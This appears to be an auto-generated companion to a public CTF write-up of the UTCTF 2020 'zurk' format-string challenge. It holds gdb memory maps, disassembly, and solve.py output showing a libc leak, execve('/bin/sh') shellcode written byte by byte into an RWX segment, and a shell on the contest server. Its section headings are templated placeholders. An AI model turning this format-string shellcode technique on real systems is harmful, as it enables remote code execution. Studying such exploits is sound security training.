# zurk

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5846AD659CAE714D`
> Repository: ByteBandits/writeups
> Original path: utctf-2020/pwn/zurk/jaiverma/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/utctf-2020/pwn/zurk/jaiverma/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** UTCTF 2020
**Difficulty:** 

## Description

Public utctf 2020 write-up for zurk.

## Concept

Reproduce the documented solution for zurk and recover the flag.

## Objective

Reproduce the documented solution for zurk and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/2 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
gdb-peda$ vmmap
Start              End                Perm      Name
0x00400000         0x00401000         r-xp      /home/jai/Documents/ctf/utctf/pwn/zurk/pwnable
0x00600000         0x00601000         r-xp      /home/jai/Documents/ctf/utctf/pwn/zurk/pwnable
0x00601000         0x00602000         rwxp      /home/jai/Documents/ctf/utctf/pwn/zurk/pwnable
0x00007ffff7dce000 0x00007ffff7f8a000 r-xp      /usr/lib/libc-2.31.so
0x00007ffff7f8a000 0x00007ffff7f8d000 r-xp      /usr/lib/libc-2.31.so
0x00007ffff7f8d000 0x00007ffff7f90000 rwxp      /usr/lib/libc-2.31.so
0x00007ffff7f90000 0x00007ffff7f96000 rwxp      mapped
0x00007ffff7fcd000 0x00007ffff7fd0000 r--p      [vvar]
0x00007ffff7fd0000 0x00007ffff7fd1000 r-xp      [vdso]
0x00007ffff7fd1000 0x00007ffff7ffb000 r-xp      /usr/lib/ld-2.31.so
0x00007ffff7ffc000 0x00007ffff7ffd000 r-xp      /usr/lib/ld-2.31.so
0x00007ffff7ffd000 0x00007ffff7ffe000 rwxp      /usr/lib/ld-2.31.so
0x00007ffff7ffe000 0x00007ffff7fff000 rwxp      mapped
0x00007ffffffde000 0x00007ffffffff000 rwxp      [stack]
0xffffffffff600000 0xffffffffff601000 --xp      [vsyscall]
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```asm
0x00000000004006ea :    call   0x400560 
   0x00000000004006ef :    lea    rax,[rbp-0x40]
   0x00000000004006f3 :    mov    esi,0x4008b2
   0x00000000004006f8 :    mov    rdi,rax
   ...
   0x000000000040075b :   lea    rax,[rbp-0x40]
   0x000000000040075f :   mov    rdi,rax
   0x0000000000400762 :   mov    eax,0x0
   0x0000000000400767 :   call   0x400530
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```asm
0x400510:    push   QWORD PTR [rip+0x200af2]        # 0x601008
   0x400516:    jmp    QWORD PTR [rip+0x200af4]        # 0x601010
   0x40051c:    nop    DWORD PTR [rax+0x0]
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python solve.py
[*] '/home/jai/Documents/ctf/utctf/pwn/zurk/pwnable'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x400000)
    RWX:      Has RWX segments
[*] '/home/jai/Documents/ctf/utctf/pwn/zurk/libc-2.23.so'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Opening connection to binary.utctf.live on port 9003: Done
[*] fgets at: 0x7f30bb515ad0
[*] libc base at: 0x7f30bb4a8000
[*] system at: 0x7f30bb4ed390
[*] return address at: 0x7ffed11ae698
[*] writing b'jh' to 0x601800
[*] payload size: 24
[*] writing b'H\xb8' to 0x601802
[*] payload size: 24
[*] writing b'/b' to 0x601804
[*] payload size: 24
[*] writing b'in' to 0x601806
[*] payload size: 24
[*] writing b'//' to 0x601808
[*] payload size: 24
[*] writing b'/s' to 0x60180a
[*] payload size: 48
[*] writing b'PH' to 0x60180c
[*] payload size: 24
[*] writing b'\x89\xe7' to 0x60180e
[*] payload size: 24
[*] writing b'hr' to 0x601810
[*] payload size: 24
[*] writing b'i\x01' to 0x601812
[*] payload size: 24
[*] writing b'\x01\x81' to 0x601814
[*] payload size: 24
[*] writing b'4$' to 0x601816
[*] payload size: 24
[*] writing b'\x01\x01' to 0x601818
[*] payload size: 24
[*] writing b'\x01\x01' to 0x60181a
[*] payload size: 24
[*] writing b'1\xf6' to 0x60181c
[*] payload size: 24
[*] writing b'Vj' to 0x60181e
[*] payload size: 24
[*] writing b'\x08^' to 0x601820
[*] payload size: 24
[*] writing b'H\x01' to 0x601822
[*] payload size: 24
[*] writing b'\xe6V' to 0x601824
[*] payload size: 24
[*] writing b'H\x89' to 0x601826
[*] payload size: 24
[*] writing b'\xe61' to 0x601828
[*] payload size: 24
[*] writing b'\xd2j' to 0x60182a
[*] payload size: 24
[*] writing b';X' to 0x60182c
[*] payload size: 24
[*] writing b'\x0f\x05' to 0x60182e
[*] payload size: 24
[*] payload size: 24
[*] payload size: 24
[*] payload size: 24
[*] payload size: 16
[*] payload size: 24

...

ls
flag.txt
cat flag.txt

$
[*] Interrupted
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `utctf-2020/pwn/zurk/jaiverma/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/utctf-2020/pwn/zurk/jaiverma/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
